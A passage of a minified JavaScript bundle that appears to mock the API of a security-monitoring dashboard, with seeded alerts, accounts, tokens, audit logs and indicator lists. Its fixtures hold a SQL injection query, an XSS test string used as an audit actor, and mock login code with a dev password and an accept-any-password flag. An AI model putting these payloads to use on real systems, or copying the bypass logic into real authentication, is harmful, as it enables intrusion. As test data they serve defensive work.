/add`)],status:`acknowledged`}),u({ruleRef:`proc_creation_win_conhost_legacy_option`,events:[h(38,`C:\\Windows\\System32\\conhost.exe`,`conhost.exe 0xffffffff -ForceV1`,re,`High`)]}),u({ruleRef:`centinela-ssh-bruteforce`,events:Array.from({length:11},(e,t)=>s.sshFailure(c(2880)+t*8e3,`bastion-01`,`root`,`192.0.2.200`)),status:`closed`,resolution:`true_positive`,groupKey:`source.ip=192.0.2.200,host.name=bastion-01`});let ae=Array.from({length:5},(e,t)=>s.web({ts:c(4320)+t*3e3,host:`web-02`,ip:`10.20.9.5`,path:`/`,status:404,ua:`Mozilla/5.0 (compatible; Nmap Scripting Engine; https://nmap.example/book/nse.html)`}));u({ruleRef:`web_susp_useragents`,events:ae,status:`closed`,resolution:`false_positive`,note:`Quarterly internal vulnerability scan.`,count:5}),u({ruleRef:`centinela-web-scanning-burst`,events:ae,status:`closed`,resolution:`false_positive`,groupKey:`source.ip=10.20.9.5,host.name=web-02`}),u({ruleRef:`centinela-sudo-user-not-in-sudoers`,events:[s.auth({ts:c(5760),host:`db-01`,program:`sudo`,text:`intern : user NOT in sudoers ; TTY=pts/1 ; PWD=/home/intern ; USER=root ; COMMAND=/usr/bin/apt install htop`,action:`sudo_not_in_sudoers`,outcome:`failure`,category:`iam`,user:`intern`})],status:`closed`,resolution:`benign`}),u({ruleRef:`web_sql_injection_in_access_logs`,events:[s.web({ts:c(7200),host:`web-02`,ip:`198.51.100.140`,path:`/products`,query:`id=1%20UNION%20SELECT%20version()`,status:500,ua:`sqlmap/1.7`})],status:`closed`,resolution:`true_positive`});for(let[e,t]of[[320,!1],[319,!1],[318,!0]])s.windowsLogon({ts:c(e),host:`WS-0187`,user:`soporte`,ip:`10.20.10.31`,success:t});s.syslogMessage({ts:c(240),host:`db-01`,pid:21450,command:`/usr/local/bin/backup.sh`,peer:`10.20.0.40`});for(let e of[150,149])s.fortigateVpnLoginFail({ts:c(e),host:`fw-01`,user:`soporte`,ip:`203.0.113.77`,peer:`10.20.0.1`});s.journaldSsh({ts:c(120),host:`app-01`,user:`mquispe`,ip:`10.20.0.10`,pid:4120}),s.sysmonLinuxProcess({ts:c(119),host:`app-01`,user:`inventario`,pid:4188,image:`/usr/bin/gzip`,commandLine:`gzip -9 /var/lib/inventario/export/stock.csv`,parentImage:`/usr/bin/bash`,parentCommandLine:`/bin/bash /opt/inventario/bin/export-stock`}),s.m365SigninFailure({ts:c(130),connector:`m365-andes`,user:`ana@example.org`,ip:`203.0.113.88`});let oe=c(zn),se=oe+24*Ln+In;l.push({alert:{id:An(se,r),ruleId:`centinela-host-silent`,ruleTitle:`A host stopped sending events`,ruleType:`system`,level:`medium`,status:`new`,resolution:null,note:null,dedupKey:`centinela-host-silent|${Rn}`,groupKey:Rn,host:Rn,techniques:[`T1685`],tactics:[`defense-impairment`],entities:{ips:[],users:[],hosts:[Rn]},firstSeen:new Date(oe).toISOString(),lastSeen:new Date(se).toISOString(),count:1,author:`Ámbar`,ruleUrl:null,license:`AGPL-3.0-only`,createdAt:new Date(se).toISOString(),updatedAt:new Date(se).toISOString()},eventIds:[]});let ce=[...s.events].sort(ir),le=l.sort((e,t)=>ar(e.alert,t.alert));return{attack:i,events:ce,alerts:le.map(e=>e.alert),alertEvents:new Map(le.map(e=>[e.alert.id,e.eventIds])),rules:a.sort(or),ruleSources:o}}function ir(e,t){return t.ts.localeCompare(e.ts)||t.id.localeCompare(e.id)}function ar(e,t){return t.lastSeen.localeCompare(e.lastSeen)||t.id.localeCompare(e.id)}function or(e,t){return l[t.level]-l[e.level]||e.title.localeCompare(t.title)||e.id.localeCompare(t.id)}function E(e,t,n,r){let i={type:`about:blank`,title:t,status:e,...n?{detail:n}:{},...r?{errors:r}:{}};return v.json(i,{status:e,headers:{"Content-Type":`application/problem+json`}})}function D(e){return E(400,`Bad Request`,`The request is invalid.`,e.issues.map(e=>({path:e.path.join(`.`),message:e.message})))}function O(e){let t=new URL(e.url).searchParams,n={};for(let e of new Set(t.keys())){let r=t.getAll(e);n[e]=r.length>1?r:r[0]??``}return n}async function k(e){try{return await e.json()}catch{return}}var A=`admin`,sr=`centinela-dev`,cr=`000000`,lr={admin:A,analyst:`ana.torres`,viewer:`luis.vega`},ur=`mock-csrf-token`,dr=6e4,j=1440*dr,fr=10,pr={analyst:`PATCH /api/alerts/:id.POST /api/alerts/bulk.POST /api/searches.DELETE /api/searches/:id.GET /api/events/export.POST /api/ingest/upload.POST /api/archive/restore.POST /api/archive/release.GET /api/rules/new.POST /api/rules/check.POST /api/rules/try.POST /api/rules.PATCH /api/rules/:id.PUT /api/rules/:id.DELETE /api/rules/:id.POST /api/rules/:id/hunt.POST /api/rules/:id/hunt/stop.POST /api/exceptions.POST /api/exceptions/reach.PATCH /api/exceptions/:id.POST /api/exceptions/:id/end.PATCH /api/entities/:kind/:name.GET /api/inventory.POST /api/inventory.POST /api/indicators/lists.PATCH /api/indicators/lists/:id.DELETE /api/indicators/lists/:id.POST /api/indicators/lists/:id/file`.split(`.`),admin:[`GET /api/accounts`,`POST /api/accounts`,`PATCH /api/accounts/:id`,`POST /api/accounts/:id/password`,`POST /api/accounts/:id/second-factor/off`,`GET /api/tokens`,`POST /api/tokens`,`POST /api/tokens/:id/revoke`,`GET /api/audit`,`POST /api/hosts`,`PATCH /api/hosts/:name`,`POST /api/connectors`,`PATCH /api/connectors/:id`,`DELETE /api/connectors/:id`,`POST /api/connectors/:id/test`]},mr=e=>`01930f6e-8a4b-7c2d-9e1f-acc0${e.toString(16).padStart(8,`0`)}`;function hr(e){return Array.from({length:4},(t,n)=>((e*7919+n*104729+4e4)%1048576).toString(32).padStart(4,`x`).slice(-4)).join(`-`)}function gr(e,t){return{account:{id:mr(e),name:``,role:`analyst`,origin:`dashboard`,secondFactor:!1,temporaryUntil:null,createdAt:new Date(Date.now()-30*j).toISOString(),createdBy:A,lastSignInAt:null,disabledAt:null,...t},password:sr,codes:t.secondFactor?[hr(1),hr(2),hr(3)]:[]}}function _r(){let e=e=>new Date(Date.now()-e).toISOString();return{signedIn:mr(1),secondFactorFor:[],anyPassword:!1,made:10,people:[gr(1,{username:A,role:`admin`,origin:`configuration`,createdBy:null,createdAt:e(40*j),lastSignInAt:e(5*dr)}),gr(2,{username:lr.analyst,name:`Ana Torres`,secondFactor:!0,lastSignInAt:e(130*dr)}),gr(3,{username:lr.viewer,name:`Luis Vega`,role:`viewer`,lastSignInAt:e(3*j)}),gr(4,{username:`marta.rios`,name:`Marta Ríos`,createdAt:e(2*j),temporaryUntil:new Date(Date.now()+5*j).toISOString()}),gr(5,{username:`night.shift`,name:T(`Contractor`,w.script),disabledAt:e(9*j),lastSignInAt:e(12*j)})]}}var M=_r();function vr(){M.anyPassword=!0}var yr=(e,t)=>e.toLowerCase()===t.toLowerCase(),br=e=>M.people.find(({account:t})=>yr(t.username,e)),xr=()=>M.people.find(({account:e})=>e.id===M.signedIn);function Sr({account:e,codes:t}){let n=M.secondFactorFor.includes(e.role);return{id:e.id,username:e.username,name:e.name,role:e.role,origin:e.origin,secondFactor:e.secondFactor,secondFactorRequired:n,recoveryCodes:t.length,pending:e.temporaryUntil===null?n&&!e.secondFactor?`second-factor`:null:`password`,expiresAt:new Date(Date.now()+720*dr).toISOString()}}var N=()=>xr()!==void 0,P=()=>xr()?.account.username??`admin`,Cr=()=>E(401,`Unauthorized`,`Sign in to continue`),F=(e,t,n)=>E(e,`Refused`,n,[{path:t,message:n}]),I=e=>E(409,`Conflict`,`The account cannot be changed so`,[{path:e,message:e}]),wr=_.all(`/api/*`,({request:e})=>{let t=xr();if(t===void 0)return;let n=new URL(e.url),{pending:r}=Sr(t);if(r!==null&&!n.pathname.startsWith(`/api/auth/`))return F(403,r,`the account cannot do anything else yet`);for(let r of[`analyst`,`admin`])if(!Re(t.account.role,r))for(let t of pr[r]){let[i,a=``]=t.split(` `);if(i===e.method&&et(n,a).matches)return F(403,`role`,`needs ${r}`)}});function Tr(e,{account:t},n){let r=e=>F(400,e,`Choose another password`);return e.length<12?r(`too-short`):e===n?r(`same`):e.toLowerCase().includes(t.username.toLowerCase())?r(`has-username`):new Set(e).size<5?r(`repeated`):void 0}function Er(e){async function t(e,t,n){let r=xr();if(r===void 0)return Cr();let i=t.safeParse(await k(e));return i.success?n(r,i.data):D(i.error)}let n=(e,t)=>M.anyPassword||t===e.password,r=()=>F(403,`password-wrong`,`That is not your password`),i=(t,n)=>e({actor:P(),action:t,target:n?.id??null,details:n?{username:n.username}:{}}),o=(e,t)=>{let n=t.replace(/[\s-]/g,``);if(/^\d{6}$/.test(n))return n!==cr;let r=e.codes.filter(e=>e!==t.trim().toLowerCase()),i=r.length<e.codes.length;return e.codes=r,i},s=e=>(M.made+=fr,e.codes=Array.from({length:fr},(e,t)=>hr(M.made+t)),{codes:e.codes}),c=(e,t)=>{if(!N())return Cr();let n=M.people.find(({account:t})=>t.id===e.id);return n===void 0?E(404,`Not Found`,`Account not found`):t(n)},l=e=>(M.made+=1,e.password=hr(M.made*31),e.account.temporaryUntil=new Date(Date.now()+7*j).toISOString(),e.password);return[_.get(`/api/auth/me`,()=>{let e=xr();return e===void 0?Cr():v.json(Sr(e))}),_.post(`/api/auth/login`,async({request:t})=>{let r=Ze.safeParse(await k(t));if(!r.success)return D(r.error);let{username:a,password:s,code:c}=r.data,l=t=>e({actor:a,action:`auth.login_failed`,target:null,details:t===void 0?{}:{reason:t}}),u=br(a)??(M.anyPassword?br(`admin`):void 0);if(!u||u.account.disabledAt!==null||!n(u,s))return l(),E(401,`Unauthorized`,`Wrong user name or password`);let{account:d}=u;if(d.temporaryUntil!==null&&Date.parse(d.temporaryUntil)<Date.now())return l(`temporary-expired`),F(401,`temporary-expired`,`The temporary password has expired`);if(d.secondFactor&&!M.anyPassword){if(c===void 0)return F(401,`code-needed`,`A code is needed`);if(!o(u,c))return l(`code-wrong`),F(401,`code-wrong`,`The code is not right`)}return M.signedIn=d.id,d.lastSignInAt=new Date().toISOString(),i(`auth.login`),document.cookie=`${Ue}=${ur}; Path=/; Secure; SameSite=Strict`,v.json(Sr(u))}),_.post(`/api/auth/logout`,()=>N()?(i(`auth.logout`),M.signedIn=null,new v(null,{status:204})):Cr()),_.post(`/api/auth/password`,({request:e})=>t(e,Ce,(e,{current:t,password:a})=>e.account.origin===`configuration`?I(`configuration`):n(e,t)?Tr(a,e,t)||(e.password=a,e.account.temporaryUntil=null,i(`auth.password`),v.json(Sr(e))):r())),_.post(`/api/auth/second-factor/draft`,({request:e})=>t(e,ke,(e,{password:t})=>{if(!n(e,t))return r();let i=`JBSWY3DPEHPK3PXPJBSWY3DPEHPK3PXP`,a=`Ambar:${encodeURIComponent(e.account.username)}`,o=new URLSearchParams({secret:i,issuer:`Ambar`}).toString(),s={secret:i.replace(/(.{4})(?=.)/g,`$1 `),uri:`otpauth://totp/${a}?${o.replaceAll(`+`,`%20`)}`,draft:`draft-of-${e.account.id}`};return v.json(s)})),_.post(`/api/auth/second-factor`,({request:e})=>t(e,Je,(e,{draft:t,code:n})=>{let r=n.replace(/[\s-]/g,``),a=/^\d{6}$/.test(r)&&r!==`000000`;return t!==`draft-of-${e.account.id}`||!a?F(400,`code-wrong`,`The code is not right`):(e.account.secondFactor=!0,i(`auth.second_factor_on`),v.json(s(e)))})),_.post(`/api/auth/second-factor/off`,({request:e})=>t(e,a,(e,{password:t,code:a})=>M.secondFactorFor.includes(e.account.role)?I(`second-factor-required`):n(e,t)?o(e,a)?(e.account.secondFactor=!1,e.codes=[],i(`auth.second_factor_off`),new v(null,{status:204})):F(403,`code-wrong`,`The code is not right`):r())),_.post(`/api/auth/recovery-codes`,({request:e})=>t(e,ke,(e,{password:t})=>n(e,t)?(i(`auth.recovery_codes`),v.json(s(e))):r())),_.get(`/api/accounts`,()=>{if(!N())return Cr();let e=M.people.map(({account:e})=>e);return v.json({items:e.toSorted((e,t)=>Number(e.disabledAt!==null)-Number(t.disabledAt!==null)||e.username.localeCompare(t.username,`en`))})}),_.post(`/api/accounts`,async({request:e})=>{if(!N())return Cr();let t=xe.safeParse(await k(e));if(!t.success)return D(t.error);if(br(t.data.username))return I(`username-taken`);M.made+=1;let n=gr(M.made,{...t.data,createdAt:new Date().toISOString(),createdBy:P()}),r=l(n);return M.people.push(n),i(`account.create`,n.account),v.json({account:n.account,temporaryPassword:r},{status:201})}),_.patch(`/api/accounts/:id`,async({params:e,request:t})=>{let n=Te.safeParse(await k(t));if(!n.success)return D(n.error);let{name:r,role:a,disabled:o}=n.data;return c(e,({account:e})=>{if(a!==void 0||o!==void 0){if(e.id===M.signedIn)return I(`own-account`);if(e.origin===`configuration`)return I(`configuration`)}return r!==void 0&&(e.name=r),a!==void 0&&(e.role=a),o!==void 0&&(e.disabledAt=o?new Date().toISOString():null),i(`account.update`,e),v.json(e)})}),_.post(`/api/accounts/:id/password`,({params:e})=>c(e,e=>{if(e.account.id===M.signedIn)return I(`own-account`);if(e.account.origin===`configuration`)return I(`configuration`);let t=l(e);return i(`account.password`,e.account),v.json({account:e.account,temporaryPassword:t})})),_.post(`/api/accounts/:id/second-factor/off`,({params:e})=>c(e,e=>e.account.id===M.signedIn?I(`own-account`):(e.account.secondFactor=!1,e.codes=[],i(`account.second_factor_off`,e.account),v.json(e.account))))]}function Dr(e,t){return e.toString(16).padStart(t,`0`)}function Or(e){return`01930f6e-8a4b-7c2d-9e1f-${Dr(e,12)}`}function kr(){let e=e=>new Date(Date.now()-e*6e4).toISOString();return{nextId:100,tokens:[{id:Or(1),label:`web-01 log shipper`,prefix:`cnt_Q2VudGlu`,sources:[`nginx_access`,`linux_auth`],hosts:[`web-01`],createdAt:e(4320),lastUsedAt:e(2),revokedAt:null},{id:Or(2),label:`old bastion agent`,prefix:`cnt_b2xkYWdl`,sources:[],hosts:[],createdAt:e(43200),lastUsedAt:e(14400),revokedAt:e(10080)}],audit:[{id:Or(10),at:e(5),actor:A,action:`auth.login`,target:null,ip:`192.0.2.10`,details:{}},{id:Or(11),at:e(60),actor:`<script>alert(1)<\/script>`,action:`auth.login_failed`,target:null,ip:`203.0.113.66`,details:{}}]}}var L=kr(),Ar=()=>E(401,`Unauthorized`,`Sign in to continue`),R=e=>{L.nextId+=1,L.audit.unshift({...e,id:Or(L.nextId),at:new Date().toISOString(),ip:`127.0.0.1`})};function jr(e){L.nextId+=1;let t=`cnt_mock${Dr(L.nextId,39)}`,n={id:Or(L.nextId),label:e.label,prefix:t.slice(0,12),sources:e.sources,hosts:e.hosts,createdAt:new Date().toISOString(),lastUsedAt:null,revokedAt:null};return L.tokens.unshift(n),R({actor:P(),action:`token.create`,target:n.id,details:{label:n.label,sources:n.sources,hosts:n.hosts}}),{token:n,secret:t}}function Mr(){return[...Er(R),_.get(`/api/tokens`,()=>N()?v.json({items:L.tokens}):Ar()),_.post(`/api/tokens`,async({request:e})=>{if(!N())return Ar();let t=Ie.safeParse(await k(e));return t.success?v.json(jr(t.data),{status:201}):D(t.error)}),_.post(`/api/tokens/:id/revoke`,({params:e})=>{if(!N())return Ar();let t=L.tokens.find(t=>t.id===e.id);return t?(t.revokedAt||(t.revokedAt=new Date().toISOString(),R({actor:P(),action:`token.revoke`,target:t.id,details:{label:t.label}})),v.json(t)):E(404,`Not Found`,`Token not found`)}),_.get(`/api/audit`,({request:e})=>{if(!N())return Ar();let t=new URL(e.url).searchParams.get(`action`),n=t?t.split(`,`):void 0,r=L.audit.filter(e=>!n||n.includes(e.action));return v.json({items:r,nextCursor:null})})]}var Nr=864e5,Pr={from:70,to:41},Fr=e=>new Date(Date.now()-e*Nr).toISOString().slice(0,10),z={enabled:!0,problem:null,days:Array.from({length:Pr.from-Pr.to+1},(e,t)=>{let n=41200+t*7919%9e3;return{day:Fr(Pr.from-t),events:n,bytes:n*62,storedBytes:n*1100,state:`archived`,until:null,problem:null}})},Ir=({from:e=``,to:t=`9`})=>({day:n})=>n>=e&&n<=t;function Lr(e,t){let n=Ir(e);return z={...z,days:z.days.map(e=>n(e)?t(e):e)},z.days.filter(n).length}var Rr=e=>v.json({...z,days:z.days.filter(Ir(e))});function zr(){let e=z.days.filter(({state:e})=>e===`waiting`).at(-1)?.day;Lr({},t=>t.day===e?{...t,state:`restored`}:t.state===`restored`&&Date.parse(t.until??``)<=Date.now()?{...t,state:`archived`,until:null}:t)}function Br(){return[_.get(`/api/archive`,({request:e})=>{let t=we.safeParse(O(e));if(!t.success)return D(t.error);let n=Rr(t.data);return zr(),n}),_.post(`/api/archive/restore`,async({request:e})=>{let t=Ee.safeParse(await k(e));if(!t.success)return D(t.error);let{keepDays:n,...r}=t.data;if(!z.enabled)return E(409,`Conflict`,`The server keeps no archive`);let i=new Date(Date.now()+n*Nr).toISOString(),a=Lr(r,e=>({...e,state:e.state===`restored`?`restored`:`waiting`,until:i,problem:null}));return a===0?E(404,`Not Found`,`No day of that range is in the archive`):(R({actor:P(),action:`events.restore`,target:null,details:{...r,days:a,keepDays:n}}),new v(Rr(r).body,{status:202,headers:{"content-type":`application/json`}}))}),_.post(`/api/archive/release`,async({request:e})=>{let t=We.safeParse(await k(e));if(!t.success)return D(t.error);let n=new Date().toISOString(),r=z.days.filter(Ir(t.data)).filter(({state:e})=>e!==`archived`);return Lr(t.data,e=>e.state===`restored`?{...e,until:n}:{...e,state:`archived`,until:null,problem:null}),r.length>0&&R({actor:P(),action:`events.release`,target:null,details:{...t.data,days:r.length}}),Rr(t.data)})]}var Vr=new Set([`clamav`,`guacamole`,`vsftpd`]),Hr=({logsource:e,supported:t})=>t&&e?.service!==void 0&&Vr.has(e.service),Ur=e=>({product:`windows`,category:e}),Wr=e=>({product:`linux`,service:e}),Gr={rules:{enabled:3088,waiting:2540},techniques:{withRules:388,seen:214},feeds:[{feed:`windows_sysmon`,rules:2196,waiting:2196,techniques:151,arrives:!1,machines:{sending:0,without:2},missing:[{logsource:Ur(`process_creation`),rules:1368},{logsource:Ur(`registry_set`),rules:222}]},{feed:`windows_security`,rules:1537,waiting:1368,techniques:96,arrives:!0,machines:{sending:2,without:0},missing:[{logsource:Ur(`process_creation`),rules:1368}]},{feed:`windows_powershell`,rules:169,waiting:169,techniques:1,arrives:!1,machines:{sending:0,without:2},missing:[{logsource:Ur(`ps_script`),rules:169}]},{feed:`linux_sysmon`,rules:180,waiting:164,techniques:14,arrives:!1,machines:{sending:0,without:5},missing:[{logsource:{product:`linux`,category:`process_creation`},rules:143}]},{feed:`fortigate`,rules:83,waiting:83,techniques:9,arrives:!1,machines:{sending:0,without:0},missing:[{logsource:{category:`proxy`},rules:55}]},{feed:`m365`,rules:9,waiting:9,techniques:0,arrives:!1,machines:{sending:0,without:0},missing:[{logsource:{product:`m365`,service:`audit`},rules:9}]},{feed:`windows_channels`,rules:212,waiting:6,techniques:0,arrives:!0,machines:{sending:2,without:0},missing:[`applocker`,`dns-server`,`ldap`,`openssh`].map((e,t)=>({logsource:{product:`windows`,service:e},rules:t<2?2:1}))},{feed:`linux_logs`,rules:36,waiting:3,techniques:0,arrives:!0,machines:{sending:5,without:0},missing:[...Vr].map(e=>({logsource:Wr(e),rules:1}))},{feed:`web_access`,rules:91,waiting:0,techniques:0,arrives:!0,machines:{sending:1,without:0},missing:[]}],unknown:0},Kr=6e4,qr=`00000000-0000-4000-8000-00000000aaaa`;function Jr(e=Date.now()){let t=t=>new Date(e-t*Kr).toISOString(),n={tenantId:qr,clientId:`00000000-0000-4000-8000-00000000bbbb`,contentTypes:[`Audit.AzureActiveDirectory`,`Audit.Exchange`],domains:[`example.org`,`example.onmicrosoft.com`],pollSeconds:300};return[{id:`01930f6e-8a4b-7c2d-9e1f-00000000c001`,kind:`m365`,name:`m365-andes`,enabled:!0,settings:n,status:`ok`,lastRunAt:t(2),lastSuccessAt:t(2),nextRunAt:t(-3),failures:0,lastError:null,progress:[{contentType:`Audit.AzureActiveDirectory`,readThrough:t(2)},{contentType:`Audit.Exchange`,readThrough:t(2)}],contentLost:0,eventsStored:18420,createdAt:t(12960),updatedAt:t(12960)},{id:`01930f6e-8a4b-7c2d-9e1f-00000000c002`,kind:`m365`,name:`m365-sucursal`,enabled:!0,settings:{...n,contentTypes:[`Audit.AzureActiveDirectory`],pollSeconds:900},status:`failing`,lastRunAt:t(4),lastSuccessAt:t(4320),nextRunAt:t(-28),failures:6,lastError:{code:`auth_failed`,message:T(`token request refused (HTTP 401) invalid_client (AADSTS7000215)`,w.script),at:t(4)},progress:[{contentType:`Audit.AzureActiveDirectory`,readThrough:t(4320)}],contentLost:1,eventsStored:2310,createdAt:t(28800),updatedAt:t(28800)}]}var B=Jr(),V=[],Yr=!0;function H(e,t,n){return v.json({type:`about:blank`,title:t,status:e,detail:n},{status:e,headers:{"Content-Type":`application/problem+json`}})}var Xr=()=>H(401,`Unauthorized`,`Sign in to continue`),Zr=()=>H(503,`Service Unavailable`,`Connectors are off on this server: set CONNECTOR_SECRET_KEY and restart`),Qr=()=>H(409,`Conflict`,`This version of Centinela cannot read this connector as it is stored; remove it and add it again`);async function $r(e){try{return await e.json()}catch{return}}var ei=100;function ti(){return[_.get(`/api/connectors`,()=>N()?v.json({items:[...B].sort((e,t)=>e.name.localeCompare(t.name)).map(e=>Yr?e:{...e,status:`unavailable`}),unreadable:V,available:Yr}):Xr()),_.post(`/api/connectors`,async({request:e})=>{if(!N())return Xr();let t=Pe.safeParse(await $r(e));if(!t.success)return H(400,`Bad Request`,`Invalid body`);if(!Yr)return Zr();if(B.length>=20)return H(409,`Conflict`,`At most 20 connectors; remove one first`);if(B.some(e=>e.name===t.data.name))return H(409,`Conflict`,`A connector with this name exists`);ei+=1;let n=new Date().toISOString(),r={id:`01930f6e-8a4b-7c2d-9e1f-${ei.toString(16).padStart(12,`0`)}`,kind:t.data.kind,name:t.data.name,enabled:!0,settings:t.data.settings,status:`waiting`,lastRunAt:null,lastSuccessAt:null,nextRunAt:null,failures:0,lastError:null,progress:t.data.settings.contentTypes.map(e=>({contentType:e,readThrough:null})),contentLost:0,eventsStored:0,createdAt:n,updatedAt:n};return B.push(r),R({actor:P(),action:`connector.create`,target:r.id,details:{kind:r.kind,name:r.name}}),v.json(r,{status:201})}),_.patch(`/api/connectors/:id`,async({params:e,request:t})=>{if(!N())return Xr();let n=g.safeParse(e),r=ye.safeParse(await $r(t));if(!n.success||!r.success)return H(400,`Bad Request`,`Invalid body`);if(r.data.credentials!==void 0&&!Yr)return Zr();if(V.some(e=>e.id===n.data.id))return Qr();let i=B.find(e=>e.id===n.data.id);return i?(r.data.enabled!==void 0&&(i.enabled=r.data.enabled),r.data.settings!==void 0&&(i.settings=r.data.settings),i.failures=0,i.nextRunAt=null,i.status=i.enabled?i.lastRunAt===null?`waiting`:i.status:`disabled`,i.updatedAt=new Date().toISOString(),R({actor:P(),action:`connector.update`,target:i.id,details:{name:i.name,...r.data.enabled===void 0?{}:{enabled:r.data.enabled},...r.data.credentials===void 0?{}:{credentials:`replaced`}}}),v.json(i)):H(404,`Not Found`,`Connector not found`)}),_.delete(`/api/connectors/:id`,({params:e})=>{if(!N())return Xr();let t=g.safeParse(e),n=t.success?B.find(e=>e.id===t.data.id)??V.find(e=>e.id===t.data.id):void 0;return n?(B=B.filter(e=>e!==n),V=V.filter(e=>e!==n),R({actor:P(),action:`connector.delete`,target:n.id,details:{kind:n.kind,name:n.name}}),new v(null,{status:204})):H(404,`Not Found`,`Connector not found`)}),_.post(`/api/connectors/:id/test`,({params:e})=>{if(!N())return Xr();if(!Yr)return Zr();let t=g.safeParse(e);if(t.success&&V.some(e=>e.id===t.data.id))return Qr();let n=t.success?B.find(e=>e.id===t.data.id):void 0;if(!n)return H(404,`Not Found`,`Connector not found`);let r=new Date().toISOString(),i=n.lastError?.code===`auth_failed`?{ok:!1,error:{...n.lastError,at:r},subscriptions:[],checkedAt:r}:{ok:!0,error:null,subscriptions:n.settings.contentTypes,checkedAt:r};return v.json(i)})]}var ni=864e5,U=e=>new Date(Date.now()+e*ni).toISOString(),ri=e=>`01a1c0de-0000-7000-8000-${e.toString(16).padStart(12,`0`)}`,ii,ai=10,W=(e,t,n=null)=>({kind:e,value:t,note:n,link:n===null?null:`https://lists.example/${encodeURIComponent(t)}`,addedAt:U(-3),expiresAt:null});function oi(e){let t=t=>e.filter(e=>e.kind===t).length;return{address:t(`address`),domain:t(`domain`),file:t(`file`),expired:0}}var si=(e,t,n,r)=>({has:n,list:{id:ri(e),name:t,origin:null,terms:null,enabled:!0,days:null,goodUntil:null,counts:oi(n),createdBy:A,createdAt:U(-40),broughtBy:A,broughtAt:U(-3),matches:0,lastMatchAt:null,lookBack:{state:`done`,from:U(-30),to:U(-3),doneFrom:U(-30),events:41212,found:0},...r}}),ci=()=>[si(1,`Bots que prueban contraseñas`,[W(`address`,`203.0.113.0/24`,T(`Botnet Sirena`,`<b>vieja</b>`)),W(`address`,`198.51.100.77`,`Escáner`),W(`domain`,`pagos-seguros.example`,`Phishing`),W(`file`,`44d88612fea8a8f36de82e1278abb02f`)],{origin:`https://lists.example/bots`,terms:`CC0`,days:7,goodUntil:U(4),matches:212,lastMatchAt:U(-.01)}),si(2,`Lista del año pasado`,[W(`domain`,`viejo.example`)],{days:30,broughtAt:U(-50),goodUntil:U(-20)}),si(3,`De un foro`,[W(`address`,`192.0.2.10`)],{matches:1e4,lastMatchAt:U(-.5),lookBack:{state:`too-many`,from:U(-30),to:U(-1),doneFrom:U(-2),events:90111,found:1e4}})],li=()=>ii??=ci(),ui=(e,t)=>t.endsWith(`.0/24`)&&e.startsWith(t.slice(0,-4));function di(e){return[...new Set(e)].flatMap(e=>li().filter(({list:e})=>e.enabled&&(e.goodUntil??U(1))>U(0)).flatMap(({list:{id:t,name:n},has:r})=>r.filter(({kind:t,value:n})=>t===`address`&&(n===e||ui(e,n))).map(r=>({...r,seen:e,list:{id:t,name:n}}))))}function fi(e){let t=new Map,n=new Map;return e.split(`
`).forEach((e,r)=>{let[i=``,...a]=e.trim().split(/[\s,;]+/);if(i===``||i.startsWith(`#`))return;let o=/^[0-9a-f]{32}(?:[0-9a-f]{8}|[0-9a-f]{32})?$/i.test(i)?`file`:/^\d+\.\d+\.\d+\.\d+(?:\/\d+)?$/.test(i)?`address`:/^[a-z0-9-]+(?:\.[a-z0-9-]+)+$/i.test(i)?`domain`:void 0,s=i.includes(`://`)?`url`:o===void 0?`unknown`:/^(?:10|127|192\.168)\./.test(i)?`not-public`:/\/[0-7]$/.test(i)?`wide`:void 0;if(o!==void 0&&s===void 0){t.set(`${o} ${i}`,W(o,i.toLowerCase(),a.join(` `)||null));return}let c=n.get(s??`unknown`)??{code:s??`unknown`,lines:0,examples:[]};c.lines+=1,c.examples.length<5&&c.examples.push({line:r+1,value:i}),n.set(c.code,c)}),{has:[...t.values()],problems:[...n.values()]}}function pi(){let e=e=>{let t=g.safeParse(e);return t.success?li().find(({list:e})=>e.id===t.data.id):void 0},n=()=>E(404,`There is no such list`),r=(e,t)=>li().some(n=>n!==t&&n.list.name.toLowerCase()===e.toLowerCase());return[_.get(`/api/indicators/lists`,()=>v.json({items:li().map(({list:e})=>e).sort((e,t)=>e.name.localeCompare(t.name))})),_.post(`/api/indicators/lists`,async({request:e})=>{let n=t.safeParse(await k(e));if(!n.success)return D(n.error);if(r(n.data.name))return E(409,`Another list has that name`);ai+=1;let i=si(ai,n.data.name,[],{...n.data,createdAt:U(0),broughtAt:U(0),lookBack:null});return li().push(i),R({actor:P(),action:`indicators.create`,target:i.list.name,details:{id:i.list.id}}),v.json(i.list,{status:201})}),_.patch(`/api/indicators/lists/:id`,async({params:t,request:i})=>{let a=e(t);if(a===void 0)return n();let o=Me.safeParse(await k(i));if(!o.success)return D(o.error);if(o.data.name!==void 0&&r(o.data.name,a))return E(409,`Another list has that name`);let s=Object.fromEntries(Object.entries(o.data).filter(([,e])=>e!==void 0));return a.list={...a.list,...s},R({actor:P(),action:`indicators.update`,target:a.list.name,details:{id:a.list.id,...s}}),v.json(a.list)}),_.delete(`/api/indicators/lists/:id`,({params:t})=>{let r=e(t);return r===void 0?n():(ii=li().filter(e=>e!==r),R({actor:P(),action:`indicators.delete`,target:r.list.name,details:{id:r.list.id}}),new v(null,{status:204}))}),_.post(`/api/indicators/lists/:id/file`,async({params:t,request:r})=>{let i=e(t);if(i===void 0)return n();let a=oe.safeParse(O(r));if(!a.success)return D(a.error);let{has:o,problems:s}=fi(await r.text()),c=new Set(i.has.map(({kind:e,value:t})=>`${e} ${t}`)),l=new Set(o.map(({kind:e,value:t})=>`${e} ${t}`)),u=a.data.mode===`add`?i.has.filter(({kind:e,value:t})=>!l.has(`${e} ${t}`)):[],{expired:d,...f}=oi(o),p=a.data.apply===`true`&&o.length>0,m={found:f,added:[...l].filter(e=>!c.has(e)).length,removed:a.data.mode===`add`?0:[...c].filter(e=>!l.has(e)).length,problems:s,applied:p};return p&&(i.has=[...u,...o],i.list={...i.list,counts:oi(i.has),broughtAt:U(0),goodUntil:i.list.days===null?null:U(i.list.days),lookBack:{state:`done`,from:U(-30),to:U(0),doneFrom:U(-30),events:41212,found:0}},R({actor:P(),action:`indicators.import`,target:i.list.name,details:{id:i.list.id,added:m.added}})),v.json(m)}),_.get(`/api/indicators/lists/:id/indicators`,({params:t,request:r})=>{let i=e(t);if(i===void 0)return n();let a=s.safeParse(O(r));if(!a.success)return D(a.error);let{q:o=``,kind:c,offset:l,limit:u}=a.data,d=i.has.filter(e=>e.value.startsWith(o.toLowerCase())&&(c===void 0||e.kind===c));return v.json({items:d.slice(l,l+u),total:d.length})})]}var mi=864e5,G=new Map([[`host db-01`,{name:`db-01`,importance:`critical`,owner:`Lucía Rojas`,note:T(`Clientes y ventas`,w.img)}],[`host 